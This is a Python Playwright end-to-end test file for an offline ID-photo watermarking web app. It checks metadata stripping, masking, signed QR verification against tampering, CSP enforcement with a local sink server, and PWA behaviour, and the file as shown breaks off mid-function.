#!/usr/bin/env python3
"""端到端測試（Playwright + Pillow）。

    python tests/e2e.py

會做的事：
1. 用 tools/serve.py 起本機伺服器（套用 public/_headers）
2. 手機尺寸 390x844 開頁面，載入後立刻切成離線
3. 上傳假身分證 → 填用途 → 用滑鼠和觸控各畫一個遮罩 → 下載照片＋發送紀錄
4. 檢查輸出：EXIF/GPS 已去除、遮罩區是黑的、浮水印鋪滿四個象限
5. 追蹤碼：出現在浮水印與發送紀錄，紀錄檔的 SHA-256 等於輸出檔
6. 數位簽章 QR：JPEG 品質 70 重壓＋縮到 60% 後仍驗證通過；竄改內容後驗證失敗；
   有裝 zbarimg 的話，順便確認一般 QR 掃描器讀得出來
7. 檢查網路紀錄：只有頁面本身，處理過程零請求；瀏覽器儲存空間沒被用到
8. 檢查 CSP 真的擋得住 fetch / 圖片外連
9. PWA：manifest、圖示、Chrome 可安裝性檢查、分享只送網址、iOS 加入主畫面說明
10. 把單一 HTML 複製到別的資料夾，用 file:// 離線再跑一次（含追蹤碼、簽章、驗證）
截圖與成品存到 docs/
"""
import hashlib
import io
import json
import pathlib
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import time
import urllib.request
import warnings

warnings.filterwarnings("ignore", category=DeprecationWarning)

from PIL import Image, ImageDraw
from playwright.sync_api import sync_playwright

ROOT = pathlib.Path(__file__).resolve().parent.parent
DOCS = ROOT / "docs"
DOCS.mkdir(exist_ok=True)
IMG_W, IMG_H = 1600, 1010
# 假證件上要遮的兩列（圖片座標）
MASK_BIRTH = (320, 335, 900, 420)
MASK_ID = (320, 740, 900, 830)
FP_RE = r"[0-9A-F]{4}(-[0-9A-F]{4}){7}"     # 128 位元指紋

results = []


def check(name, ok, detail=""):
    results.append((name, ok))
    print(("PASS " if ok else "FAIL ") + name + (f"  ({detail})" if detail else ""))


def free_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


VIOLATION_HOOK = """
window.__csp = [];
document.addEventListener('securitypolicyviolation', e => {
  window.__csp.push(e.violatedDirective + ' ' + e.blockedURI);
});
"""


def launch(pw):
    try:
        return pw.chromium.launch()
    except Exception:  # 沒裝 Playwright 自帶的 Chromium 就改用本機 Chrome
        return pw.chromium.launch(channel="chrome", headless=True)


def wait_text(page, sel, cond, tries=100):
    """CSP 禁止 eval，所以不能用 wait_for_function，改成輪詢。"""
    t = ""
    for _ in range(tries):
        t = page.inner_text(sel)
        if cond(t):
            return t
        page.wait_for_timeout(100)
    return t


def canvas_point(page, ix, iy):
    box = page.locator("#canvas").bounding_box()
    return box["x"] + ix / IMG_W * box["width"], box["y"] + iy / IMG_H * box["height"]


def mouse_drag(page, rect):
    x0, y0 = canvas_point(page, rect[0], rect[1])
    x1, y1 = canvas_point(page, rect[2], rect[3])
    page.mouse.move(x0, y0)
    page.mouse.down()
    page.mouse.move((x0 + x1) / 2, (y0 + y1) / 2, steps=5)
    page.mouse.move(x1, y1, steps=5)
    page.mouse.up()


def touch_drag(page, cdp, rect):
    x0, y0 = canvas_point(page, rect[0], rect[1])
    x1, y1 = canvas_point(page, rect[2], rect[3])
    cdp.send("Input.dispatchTouchEvent", {"type": "touchStart", "touchPoints": [{"x": x0, "y": y0}]})
    for i in range(1, 9):
        t = i / 8
        cdp.send("Input.dispatchTouchEvent", {"type": "touchMove",
                 "touchPoints": [{"x": x0 + (x1 - x0) * t, "y": y0 + (y1 - y0) * t}]})
    cdp.send("Input.dispatchTouchEvent", {"type": "touchEnd", "touchPoints": []})


FAKE = None          # main() 產生假證件後設定


def to_step4(p, purpose="租屋"):
    """選照片、填用途，直接點上方步驟列跳到第 5 步（安裝／分享在這裡）。"""
    p.set_input_files("#file", str(FAKE))
    p.wait_for_selector("#stage:not(.hidden)")
    p.click("#steps button[data-step='2']")
    p.fill("#purpose", purpose)
    p.click("#steps button[data-step='5']")
    p.wait_for_selector("#step5:not(.hidden)")


def clear_photo(page):
    """「清除照片」在第 5 步。"""
    if not page.is_visible("#step5"):
        page.click("#steps button[data-step='5']")
    page.click("#clearBtn")
    page.wait_for_selector("#clearedBox:not(.hidden)")


def step_nav_checks(p, tag=""):
    """上方步驟列可以點：沒照片只能在第 1 步；沒填用途跳 3／4 會回到第 2 步；之後可任意前後跳。"""
    dis = p.eval_on_selector_all("#steps button", "bs => bs.map(b => b.disabled)")
    check(f"{tag}步驟列：還沒選照片時 2～5 不能點", dis == [False, True, True, True, True], str(dis))
    p.set_input_files("#file", str(FAKE))
    p.wait_for_selector("#stage:not(.hidden)")
    dis = p.eval_on_selector_all("#steps button", "bs => bs.map(b => b.disabled)")
    check(f"{tag}步驟列：選了照片後五步都能點", dis == [False] * 5, str(dis))
    p.click("#steps button[data-step='2']")
    p.fill("#purpose", "")
    p.click("#steps button[data-step='1']")
    p.click("#steps button[data-step='4']")
    check(f"{tag}步驟列：沒填用途直接點第 4 步，會停在第 2 步並提示",
          p.is_visible("#step2") and p.is_visible("#purposeErr") and not p.is_visible("#step4"))
    p.fill("#purpose", "租屋")
    seen = []
    for n in ("4", "1", "3", "5", "2", "4"):
        p.click(f"#steps button[data-step='{n}']")
        cur = p.get_attribute("#steps li[aria-current='step']", "data-step")
        vis = p.is_visible("#step" + n) if n != "1" else p.is_visible("#rotateRow")
        seen.append((n, cur, vis))
    check(f"{tag}步驟列：4→1→3→5→2→4 任意切換，畫面和目前步驟都對",
          all(cur == n and vis for n, cur, vis in seen), str(seen))
    check(f"{tag}第 4 步只有下載／分享：「傳給誰」預設收起、沒有「覺得好用」和「清除照片」",
          p.is_visible("#downloadBtn") and not p.is_visible("#recipient") and not p.eval_on_selector("#recordMore", "e => e.open")
          and not p.is_visible("#enjoyBox") and not p.is_visible("#clearBtn"))
    p.click("#to5")
    check(f"{tag}第 5 步有「清除照片」和「覺得好用？」（安裝成 App、分享給朋友）",
          p.is_visible("#step5") and p.is_visible("#clearBtn") and p.is_visible("#enjoyBox") and p.is_visible("#shareToolBtn"))
    p.click("#clearBtn")
    cur = p.get_attribute("#steps li[aria-current='step']", "data-step")
    dis = p.eval_on_selector_all("#steps button", "bs => bs.map(b => b.disabled)")
    check(f"{tag}按「清除照片」後停在第 5 步：照片清掉，「覺得好用？」還在",
          cur == "5" and p.is_visible("#step5") and not p.is_visible("#stage") and p.is_visible("#clearedNote")
          and not p.is_visible("#clearBtn") and not p.is_visible("#back4") and p.is_visible("#enjoyBox")
          and p.is_visible("#shareToolBtn") and dis == [False, True, True, True, False], f"{cur} {dis}")
    p.click("#nextPhoto")
    check(f"{tag}按「處理下一張」回到第 1 步選照片", p.is_visible("#step1") and p.is_visible("#pickBtn"))
    p.set_input_files("#file", str(FAKE))
    p.wait_for_selector("#stage:not(.hidden)")
    p.click("#steps button[data-step='2']")
    check(f"{tag}處理下一張時，上一張的用途已經清掉", p.input_value("#purpose") == "")
    p.fill("#purpose", "租屋")
    p.click("#steps button[data-step='5']")


def run_flow(page, fake, out_path, cdp=None, shots=False, sign=False, tag=""):
    page.set_input_files("#file", str(fake))
    page.wait_for_selector("#stage:not(.hidden)")
    if shots:
        page.screenshot(path=str(DOCS / "mobile-1-photo.png"))
    page.click("#to2")
    page.fill("#purpose", "")
    # 沒填用途不能往下
    page.click("#to3")
    check(f"{tag}沒填用途會被擋下", page.is_visible("#purposeErr"))
    page.fill("#purpose", "租屋")
    if not page.is_visible("#optSig"):
        page.click("#advMore summary")
    page.set_checked("#optSig", sign)
    if shots:
        page.click("#advMore summary")   # 截圖時收起來，維持乾淨
        page.screenshot(path=str(DOCS / "mobile-2-watermark.png"))
    page.click("#to3")
    page.wait_for_selector("#step3:not(.hidden)")
    page.wait_for_timeout(100)
    page.locator("#canvas").scroll_into_view_if_needed()
    mouse_drag(page, MASK_BIRTH)
    if cdp:
        touch_drag(page, cdp, MASK_ID)
    else:
        mouse_drag(page, MASK_ID)
    n = page.inner_text("#maskCount")
    check(f"{tag}滑鼠＋觸控各畫一個遮罩", n == "2", f"maskCount={n}")
    if shots:
        page.screenshot(path=str(DOCS / "mobile-3-mask.png"))
    page.click("#to4")
    page.wait_for_selector("#step4:not(.hidden)")
    if sign:
        wait_text(page, "#checklist", lambda t: "Ed25519" in t or "P-256" in t)
    page.wait_for_timeout(100)
    if shots:
        page.screenshot(path=str(DOCS / "mobile-4-download.png"))
    code = page.inner_text("#checklist .code").strip()
    preview = page.inner_text("#wmPreview")
    check(f"{tag}追蹤碼格式正確（無 0/O/1/I）且出現在浮水印文字",
          re.fullmatch(r"#[2-9A-HJ-NP-Z]{4}", code) is not None and preview.endswith(" " + code), f"{code} / {preview}")
    with page.expect_download() as dl:
        page.click("#downloadBtn")
    d = dl.value
    d.save_as(str(out_path))
    check(f"{tag}下載檔名", d.suggested_filename.startswith("證件_租屋_") and d.suggested_filename.endswith(".jpg")
          and code[1:] in d.suggested_filename, d.suggested_filename)
    check(f"{tag}「傳給誰」預設收起、不填", not page.is_visible("#recipient") and page.input_value("#recipient") == "")
    page.click("#recordMore > summary")
    page.fill("#recipient", "房東王先生")
    with page.expect_download() as dl:
        page.click("#recordBtn")
    rec_path = pathlib.Path(tempfile.mkdtemp()) / (out_path.stem + "_record.txt")
    dl.value.save_as(str(rec_path))
    rec = rec_path.read_text(encoding="utf-8-sig")
    sha = hashlib.sha256(out_path.read_bytes()).hexdigest()
    check(f"{tag}發送紀錄含追蹤碼、用途、收件人",
          f"追蹤碼：{code}" in rec and "用途：租屋" in rec and "房東王先生" in rec and f"{code}" in rec.split("浮水印：")[1].splitlines()[0])
    check(f"{tag}發送紀錄的 SHA-256 等於下載的照片", f"照片 SHA-256：{sha}" in rec, sha[:16])
    if sign:
        check(f"{tag}發送紀錄記下簽章指紋", re.search("公鑰指紋 " + FP_RE, rec) is not None)
    return code


def verify_output(path, src):
    im = Image.open(path)
    check("輸出尺寸與原圖一致", im.size == (IMG_W, IMG_H), str(im.size))
    exif = im.getexif()
    check("輸出沒有 EXIF / GPS", len(exif) == 0 and "exif" not in im.info, f"tags={len(exif)}")
    src_exif = Image.open(src).getexif()
    check("（對照）原始檔確實有 GPS", 0x8825 in src_exif)
    rgb = im.convert("RGB")
    orig = Image.open(src).convert("RGB")
    for name, r in (("出生欄", MASK_BIRTH), ("統一編號欄", MASK_ID)):
        crop = rgb.crop(r)
        px = list(crop.getdata())
        # 遮罩上面還會疊浮水印，所以看「幾乎沒有亮像素」
        bright = sum(1 for p in px if max(p) > 140) / len(px)
        check(f"{name}已塗黑", bright < 0.01, f"亮像素比例={bright:.4f}")
    # 浮水印要鋪滿：四個象限都要出現偏紅、且跟原圖不同的像素
    w, h = IMG_W, IMG_H
    ok_all = True
    for qx in (0, 1):
        for qy in (0, 1):
            box = (qx * w // 2, qy * h // 2, (qx + 1) * w // 2, (qy + 1) * h // 2)
            a, b = rgb.crop(box).getdata(), orig.crop(box).getdata()
            reddish = sum(1 for p, o in zip(a, b) if p[0] - p[2] > 40 and abs(p[0] - o[0]) + abs(p[2] - o[2]) > 40)
            ratio = reddish / (len(a))
            ok_all &= ratio > 0.02
    check("浮水印鋪滿四個象限", ok_all)


# ---------- 簽章 QR ----------
def qr_src():
    html = (ROOT / "public" / "watermark" / "index.html").read_text(encoding="utf-8")
    return html.split("// QR-BEGIN", 1)[1].split("// QR-END", 1)[0]


def qr_box(w, h, size):
    """跟 index.html 的 drawQR 用同一套公式算 QR 位置。"""
    s = min(w, h)
    mod = max(3, int(s / 250 + 0.5))
    total = (size + 6) * mod
    margin = int(s * 0.02 + 0.5)
    return w - total - margin, h - total - margin, mod, total


def tampered_copy(page, src, dst):
    """用工具自己的 QR 解碼器讀出內容，把用途改成「銀行」再編回去貼上（簽章、公鑰都不變）。
    page.evaluate 走 DevTools 協定，不受頁面 CSP 的 eval 限制。"""
    im = Image.open(src).convert("L")
    w, h = im.size
    crop = im.crop((w // 2, h // 2, w, h))
    js = "(g) => { " + qr_src() + """
      const b = QR.decodeImage(new Uint8Array(g.d), g.w, g.h);
      if (!b) return null;
      const t = new TextDecoder().decode(b).replace('\\n租屋\\n', '\\n銀行\\n');
      const q = QR.encode(new TextEncoder().encode(t));
      return { text: t, size: q.size, mod: q.mod };
    }"""
    r = page.evaluate(js, {"d": list(crop.getdata()), "w": crop.width, "h": crop.height})
    if not r:
        return None
    out = Image.open(src).convert("RGB")
    x0, y0, mod, total = qr_box(w, h, r["size"])
    dr = ImageDraw.Draw(out)
    dr.rectangle((x0, y0, x0 + total - 1, y0 + total - 1), fill="white")
    for y, row in enumerate(r["mod"]):
        for x, v in enumerate(row):
            if v:
                px, py = x0 + (x + 3) * mod, y0 + (y + 3) * mod
                dr.rectangle((px, py, px + mod - 1, py + mod - 1), fill="black")
    out.save(dst, quality=92)
    return r["text"]


def legacy_signed_copy(page, src, dst):
    """用瀏覽器 WebCrypto 產生舊版格式（指紋只有前 8 bytes）的簽章 QR，貼到照片上。"""
    js = "async () => { " + qr_src() + """
      const kp = await crypto.subtle.generateKey({name: 'ECDSA', namedCurve: 'P-256'}, true, ['sign', 'verify']);
      const raw = new Uint8Array(await crypto.subtle.exportKey('raw', kp.publicKey));
      const h = new Uint8Array(await crypto.subtle.digest('SHA-256', raw));
      const fp = Array.from(h.slice(0, 8)).map(b => b.toString(16).padStart(2, '0')).join('').toUpperCase().match(/.{4}/g).join('-');
      const b64u = a => btoa(String.fromCharCode(...a)).replace(/\\+/g, '-').replace(/\\//g, '_').replace(/=+$/, '');
      const msg = ['IDWM1 p256', '租屋', '2026/11/29', '#ABCD', fp].join('\\n');
      const sig = new Uint8Array(await crypto.subtle.sign({name: 'ECDSA', hash: 'SHA-256'}, kp.privateKey, new TextEncoder().encode(msg)));
      const q = QR.encode(new TextEncoder().encode(msg + '\\n' + b64u(sig) + '\\n' + b64u(raw)));
      return { size: q.size, mod: q.mod };
    }"""
    r = page.evaluate(js)
    if not r:
        return False
    out = Image.open(src).convert("RGB")
    w, h = out.size
    x0, y0, mod, total = qr_box(w, h, r["size"])
    dr = ImageDraw.Draw(out)
    dr.rectangle((x0, y0, x0 + total - 1, y0 + total - 1), fill="white")
    for y, row in enumerate(r["mod"]):
        for x, v in enumerate(row):
            if v:
                px, py = x0 + (x + 3) * mod, y0 + (y + 3) * mod
                dr.rectangle((px, py, px + mod - 1, py + mod - 1), fill="black")
    out.save(dst, quality=92)
    return True


def mask_edge_checks(b, base):
    """遮罩對齊整數像素：同樣的遮罩、浮水印，分別畫在純綠和純洋紅的照片上。
    遮罩範圍（往外取整、含邊緣）兩張輸出要一模一樣；只要有一點原圖透出，兩張就會不同。"""
    import math

    def run(color):
        src = pathlib.Path(tempfile.mkdtemp()) / "solid.png"
        Image.new("RGB", (1203, 797), color).save(src)
        c = b.new_context(viewport={"width": 390, "height": 844}, device_scale_factor=2, is_mobile=True, has_touch=True,
                          accept_downloads=True)
        p = c.new_page()
        p.goto(base)
        p.set_input_files("#file", str(src))
        p.wait_for_selector("#stage:not(.hidden)")
        p.click("#to2")
        p.fill("#purpose", "租屋")
        p.click("#advMore > summary")
        p.uncheck("#optLines")
        p.uncheck("#optTrace")                 # 追蹤碼隨機，關掉讓兩張浮水印一樣
        p.click("#to3")
        p.wait_for_selector("#step3:not(.hidden)")
        rect = p.evaluate("""() => {
          const c = document.getElementById('canvas'), r = c.getBoundingClientRect();
          const sx = c.width / r.width, sy = c.height / r.height;
          const a = [37.37, 41.61], z = [211.53, 163.29];          // 故意用小數位置
          const ev = (type, x, y) => c.dispatchEvent(new PointerEvent(type, {pointerId: 31, pointerType: 'touch',
            isPrimary: true, clientX: r.left + x, clientY: r.top + y, bubbles: true, cancelable: true}));
          ev('pointerdown', ...a); ev('pointermove', ...z); ev('pointerup', ...z);
          return [a[0] * sx, a[1] * sy, z[0] * sx, z[1] * sy];
        }""")
        p.click("#to4")
        p.click("#step4 summary:has-text('檔案格式')")
        p.click("#format .chip[data-v='png']")
        with p.expect_download() as dl:
            p.click("#downloadBtn")
        out = pathlib.Path(tempfile.mkdtemp()) / "mask.png"
        dl.value.save_as(str(out))
        mn = p.get_attribute("#opacity", "min")
        c.close()
        return Image.open(out).convert("RGBA"), rect, mn

    ga, rect, mn = run((0, 255, 0))
    mb, rect2, _ = run((255, 0, 255))
    x0, y0, x1, y1 = rect
    fx0, fy0, fx1, fy1 = math.floor(x0), math.floor(y0), math.ceil(x1), math.ceil(y1)
    frac = any(abs(v - round(v)) > 0.01 for v in rect)
    check("［遮罩］測試座標確實是小數（才測得到邊緣）", frac and rect == rect2, f"{x0:.2f},{y0:.2f}-{x1:.2f},{y1:.2f}")
    diff = opaque = 0
    for y in range(fy0, fy1):
        for x in range(fx0, fx1):
            pa, pb = ga.getpixel((x, y)), mb.getpixel((x, y))
            diff += pa != pb
            opaque += pa[3] == 255
    n = (fx1 - fx0) * (fy1 - fy0)
    check("［遮罩］遮罩範圍含邊緣，沒有任何原圖顏色透出（綠底、洋紅底輸出完全相同）", diff == 0 and opaque == n,
          f"diff={diff} opaque={opaque}/{n} rect={fx0},{fy0}-{fx1},{fy1}")
    my = (fy0 + fy1) // 2
    outside = [ga.getpixel((fx0 - 1, my)) != mb.getpixel((fx0 - 1, my)), ga.getpixel((fx1, my)) != mb.getpixel((fx1, my))]
    check("［遮罩］遮罩外緊鄰的像素仍是原圖（沒有多遮）", all(outside), str(outside))
    check("［浮水印］濃淡最低 25%", mn == "25")


def verify_image(page, path):
    if not page.is_visible("#verifyPanel"):     # 已經在驗證畫面就直接換一張
        if not page.is_visible("#safe"):          # 步驟 2、3 不顯示，先回步驟 1（照片會保留）
            page.click("#steps button[data-step='1']")
        if not page.eval_on_selector("#safe", "e => e.open"):
            page.click("#safe > summary")        # 「驗證一張照片」收在「為什麼可以放心」第 5 點
        page.click("#verifyLink")
    page.wait_for_selector("#verifyPanel:not(.hidden)")
    page.set_input_files("#vFile", str(path))
    res = wait_text(page, "#vResult", lambda t: bool(t) and "檢查中" not in t)
    return res, page.inner_text("#vInfo")


def signed_checks(page, out, tmp, tag="", shots=False, key_file=None):
    """簽章 QR：重壓縮＋縮小後仍通過，竄改後失敗。"""
    im = Image.open(out).convert("RGB")
    small = tmp / f"recompressed{len(results)}.jpg"
    im.resize((round(im.width * 0.6), round(im.height * 0.6)), Image.LANCZOS).save(small, quality=70)
    res, info = verify_image(page, small)
    check(f"{tag}簽章：JPEG 品質 70＋縮到 60% 後驗證通過", "QR 裡的用途、日期、追蹤碼沒被改過" in res, f"{res} / {info!r}")
    check(f"{tag}驗證畫面顯示用途、追蹤碼、公鑰指紋",
          "租屋" in info and re.search(r"#[2-9A-HJ-NP-Z]{4}", info) is not None and re.search(FP_RE, info) is not None)
    if key_file:
        page.set_input_files("#vKeyFile", str(key_file))
        info2 = wait_text(page, "#vInfo", lambda t: "你的金鑰" in t, tries=30)
        check(f"{tag}載入自己的金鑰檔，比對指紋相同", "指紋相同" in info2, info2[-40:])
    if shots:
        page.screenshot(path=str(DOCS / "v3-verify.png"))
    page.click("#vBack")
    bad = tmp / f"tampered{len(results)}.jpg"
    t = tampered_copy(page, out, bad)
    check(f"{tag}（對照）讀得出原 QR 並改掉用途", t is not None and "\n銀行\n" in t)
    res, _ = verify_image(page, bad)
    check(f"{tag}竄改用途後驗證失敗", "驗證失敗" in res, res)
    check(f"{tag}驗證畫面說明只能證明 QR 文字", "不能證明照片其他地方" in page.inner_text("#vOut"))
    page.click("#vBack")
    legacy = tmp / f"legacy{len(results)}.jpg"
    if legacy_signed_copy(page, out, legacy):
        res, info = verify_image(page, legacy)
        check(f"{tag}舊版（64 位元指紋）簽章的照片仍可驗證", "沒被改過" in res and re.search(FP_RE, info) is not None, res)
        page.click("#vBack")


def attacker_server():
    """假的「收資料」伺服器：任何請求打到它就記下來。用來證明瀏覽器真的沒送出。"""
    import http.server
    import threading
    hits = []

    class H(http.server.BaseHTTPRequestHandler):
        def _hit(self):
            hits.append(self.command + " " + self.path)
            self.send_response(204)
            self.end_headers()
        do_GET = do_POST = _hit

        def log_message(self, *a):
            pass

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv, hits


# ---------- PWA ----------
def pwa_checks(pw, base, tmp):
    with urllib.request.urlopen(base + "manifest.webmanifest") as r:
        ctype = r.headers.get("Content-Type", "")
        m = json.loads(r.read().decode("utf-8"))
    check("manifest 內容正確", m["name"] == "證件照浮水印" and m["short_name"] == "證件浮水印" and
          m["display"] == "standalone" and m["start_url"] == "./" and m["scope"] == "./", ctype)
    sizes = {}
    for ic in m["icons"] + [{"src": "icons/apple-touch-icon-180.png", "sizes": "180x180"}]:
        with urllib.request.urlopen(base + ic["src"]) as r:
            im = Image.open(io.BytesIO(r.read()))
            sizes[ic["src"]] = im.size == tuple(int(x) for x in ic["sizes"].split("x"))
    check("圖示都在、尺寸正確（192／512／maskable／apple 180）", all(sizes.values()) and len(sizes) == 4, str(sizes))
    check("有 maskable 圖示", any(i.get("purpose") == "maskable" for i in m["icons"]))

    # Chrome 的可安裝性檢查要用非無痕的 profile
    ctx = pw.chromium.launch_persistent_context(str(tmp / "profile"), channel="chrome", headless=True,
                                                viewport={"width": 390, "height": 844}, device_scale_factor=3)
    ctx.add_init_script(VIOLATION_HOOK + """
      window.__shared = [];
      navigator.share = (d) => { window.__shared.push(Object.keys(d).sort().join(',') + '|' + d.url); return Promise.resolve(); };
      navigator.canShare = () => true;
    """)
    page = ctx.pages[0] if ctx.pages else ctx.new_page()
    reqs = []
    page.on("request", lambda q: reqs.append(q.url))
    page.goto(base)
    page.wait_for_load_state("load")
    cdp = ctx.new_cdp_session(page)
    errs = []
    for _ in range(30):
        errs = cdp.send("Page.getInstallabilityErrors")["installabilityErrors"]
        if not errs:
            break
        page.wait_for_timeout(200)
    check("Chrome 可安裝性檢查通過（不需要 Service Worker）", errs == [], str(errs))
    mf = cdp.send("Page.getAppManifest")
    check("Chrome 讀到 manifest、沒有解析錯誤",
          mf.get("url", "").endswith("manifest.webmanifest") and not mf.get("errors"), str(mf.get("errors")))
    check("一開始看不到「安裝成 App」「分享給朋友」（在第 5 步）",
          not page.is_visible("#installBtn") and not page.is_visible("#shareToolBtn"))
    to_step4(page)
    check("第 5 步「安裝成 App」按鈕顯示", page.is_visible("#installBtn"))
    page.click("#shareToolBtn")
    shared = page.evaluate("window.__shared")
    check("分享給朋友：只分享網址，不帶任何檔案", shared == [f"text,title,url|{base}"], str(shared))
    check("PWA 相關資源沒有 CSP 違規", page.evaluate("window.__csp") == [], str(page.evaluate("window.__csp")))
    page.locator("#enjoyBox").scroll_into_view_if_needed()
    page.screenshot(path=str(DOCS / "v3-install.png"))
    others = [u for u in reqs if not u.startswith(base)]
    check("PWA 頁面零外部請求（只抓自己的 HTML／manifest／圖示）", others == [], str(others))
    ctx.close()

    b = launch(pw)
    # 沒有 Web Share 的瀏覽器：複製網址
    c2 = b.new_context(viewport={"width": 390, "height": 844}, permissions=["clipboard-read", "clipboard-write"])
    c2.add_init_script("delete Navigator.prototype.share; delete Navigator.prototype.canShare;")
    p = c2.new_page()
    p.goto(base)
    to_step4(p)
    p.click("#shareToolBtn")
    note = wait_text(p, "#shareNote", lambda t: bool(t), tries=30)
    clip = p.evaluate("navigator.clipboard.readText()")
    check("不支援分享時改成複製網址", note == "已複製網址" and clip == base, f"{note} / {clip}")
    c2.close()

    coach_checks(b, base)
    step2_layout_checks(b, base)
    safe_section_checks(b, base)
    zoom_checks(b, base)
    clear_all_checks(b, base)
    mask_edge_checks(b, base)
    b.close()


# ---------- 安裝教學（依裝置顯示不同步驟） ----------
IOS = "Mozilla/5.0 (iPhone; CPU iPhone OS {os} like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) {tail}"
UAS = {
    "ios26": IOS.format(os="18_6", tail="Version/26.0 Mobile/15E148 Safari/604.1"),
    "ios18": IOS.format(os="18_0", tail="Version/18.0 Mobile/15E148 Safari/604.1"),
    "ipad": ("Mozilla/5.0 (iPad; CPU OS 18_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) "
             "Version/18.0 Mobile/15E148 Safari/604.1"),
    "ios-chrome": IOS.format(os="18_0", tail="CriOS/131.0.6778.73 Mobile/15E148 Safari/604.1"),
    "ios-line": IOS.format(os="18_6", tail="Mobile/15E148 Safari Line/15.19.0"),
    "android-chrome": ("Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) "
                       "Chrome/131.0.0.0 Mobile Safari/537.36"),
    "samsung": ("Mozilla/5.0 (Linux; Android 15; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) "
                "SamsungBrowser/27.0 Chrome/125.0.0.0 Mobile Safari/537.36"),
    "android-ig": ("Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) "
                   "Chrome/131.0.0.0 Mobile Safari/537.36 Instagram 350.0.0.0"),
}


def coach_steps(p):
    """依序讀出每一步：(文字＋補充說明, 圖示數)。"""
    out = []
    while True:
        sub = p.inner_text("#coachSub") if p.is_visible("#coachSub") else ""
        out.append((p.inner_text("#coachText") + " " + sub, p.locator("#coachIcon > svg, #coachIcon > .sheet").count()))
        if p.inner_text("#coachNext") == "知道了":
            return out
        p.click("#coachNext")


RAW_SRC = "https://raw.githubusercontent.com/JamesShieh0510/id-watermark/main/public/watermark/index.html"


def ai_button_checks(p, li):
    """「請 AI 幫你檢查」：純連結、問題寫死、只帶網址，不帶照片或輸入內容。"""
    from urllib.parse import urlsplit, parse_qs
    check("「為什麼可以放心」第 6 點是「請 AI 幫你檢查」", "請 AI 幫你檢查" in li.inner_text())
    for sel, host, path in (("#askGpt", "chatgpt.com", "/"), ("#askClaude", "claude.ai", "/new")):
        a = p.locator(sel)
        href = a.get_attribute("href")
        u = urlsplit(href)
        q = parse_qs(u.query)
        prompt = q.get("q", [""])[0]
        check(f"{sel}：連到 {host}{path}、只有 q 參數", u.scheme == "https" and u.netloc == host and u.path == path
              and list(q) == ["q"], href[:80])
        check(f"{sel}：問題要求讀原始碼、附原始碼網址、要說出沒確認的部分",
              RAW_SRC in prompt and "tools.alphacurve.io/watermark/" in prompt and "不要只相信" in prompt
              and "不要猜" in prompt, prompt[:60])
        check(f"{sel}：新分頁開啟、不送 referrer", a.get_attribute("target") == "_blank"
              and "noreferrer" in a.get_attribute("rel"))
        check(f"{sel}：有 logo（內嵌 SVG，不連外）", a.locator("svg path").count() == 1
              and a.locator("img").count() == 0)
    # 「複製問題」：複製的內容跟連結裡的問題一樣
    gpt_q = parse_qs(urlsplit(p.get_attribute("#askGpt", "href")).query)["q"][0]
    p.evaluate("() => { window.__copied = null; navigator.clipboard.writeText = t => { window.__copied = t; return Promise.resolve(); }; }")
    p.click("#askCopy")
    p.wait_for_function("document.getElementById('askCopyNote').textContent.length > 0")
    check("「複製問題」複製的內容跟連結裡的問題一樣", p.evaluate("window.__copied") == gpt_q
          and "已複製" in p.inner_text("#askCopyNote"))
    p.evaluate("() => { navigator.clipboard.writeText = () => Promise.reject(new Error('no')); }")
    p.click("#askCopy")
    p.wait_for_selector("#askText:not(.hidden)")
    check("不能自動複製時，顯示問題讓使用者自己複製", p.input_value("#askText") == gpt_q
          and "長按" in p.inner_text("#askCopyNote"))
    check("說明 Claude 會先顯示安全提醒", "安全提醒" in li.inner_text() and "複製問題" in li.inner_text())
    # 填了用途之後，連結也不會變（沒有帶入使用者資料）
    before = p.get_attribute("#askGpt", "href")
    p.evaluate("document.getElementById('purpose').value = '租屋申請 王小明'")
    check("「請 AI 幫你檢查」連結不含使用者輸入", p.get_attribute("#askGpt", "href") == before
          and "%E7%8E%8B%E5%B0%8F%E6%98%8E" not in before)


def geo_checks(p, site, url, tag):
    """GEO／SEO：canonical、Open Graph、JSON-LD，給搜尋引擎和 AI 讀。"""
    import urllib.request
    canon = p.get_attribute("link[rel=canonical]", "href")
    want = "https://tools.alphacurve.io/" + url[len(site):]
    check(f"{tag}：canonical 是正式網址", canon == want, canon)
    og = p.evaluate("Object.fromEntries([...document.querySelectorAll('meta[property^=\"og:\"]')].map(m => [m.getAttribute('property'), m.content]))")
    check(f"{tag}：Open Graph 標題、說明、網址、圖片齊全", all(og.get(k) for k in
          ("og:title", "og:description", "og:url", "og:image")) and og["og:url"] == want, str(og))
    img = og.get("og:image", "").replace("https://tools.alphacurve.io/", site)
    with urllib.request.urlopen(img) as r:
        check(f"{tag}：og:image 檔案存在", r.status == 200 and r.headers.get_content_type() == "image/png")
    blocks = p.evaluate("[...document.querySelectorAll('script[type=\"application/ld+json\"]')].map(s => s.textContent)")
    ok = False
    try:
        data = [json.loads(b) for b in blocks]
        ok = len(data) == 1 and data[0]["@context"] == "https://schema.org" and data[0]["@graph"]
    except Exception:
        pass
    check(f"{tag}：JSON-LD 結構化資料是合法 JSON", ok, str(blocks)[:120])
    if tag == "首頁":
        for path, ctype, must in (("robots.txt", "text/plain", "Sitemap: https://tools.alphacurve.io/sitemap.xml"),
                                  ("sitemap.xml", "xml", "https://tools.alphacurve.io/watermark/"),
                                  ("llms.txt", "text/plain", RAW_SRC)):
            with urllib.request.urlopen(site + path) as r:
                body = r.read().decode("utf-8")
                check(f"{path} 可以讀取、內容正確", r.status == 200 and ctype in r.headers.get("Content-Type", "")
                      and must in body, r.headers.get("Content-Type"))


def clear_all_checks(b, base):
    """「清除照片」要把用途、收件人、檔案選擇、驗證畫面的狀態都清掉。"""
    c = b.new_context(viewport={"width": 390, "height": 844}, is_mobile=True, has_touch=True)
    p = c.new_page()
    p.goto(base)
    to_step4(p, purpose="租屋申請")
    p.evaluate("document.getElementById('recipient').value = '房東'")
    p.click("#clearBtn")
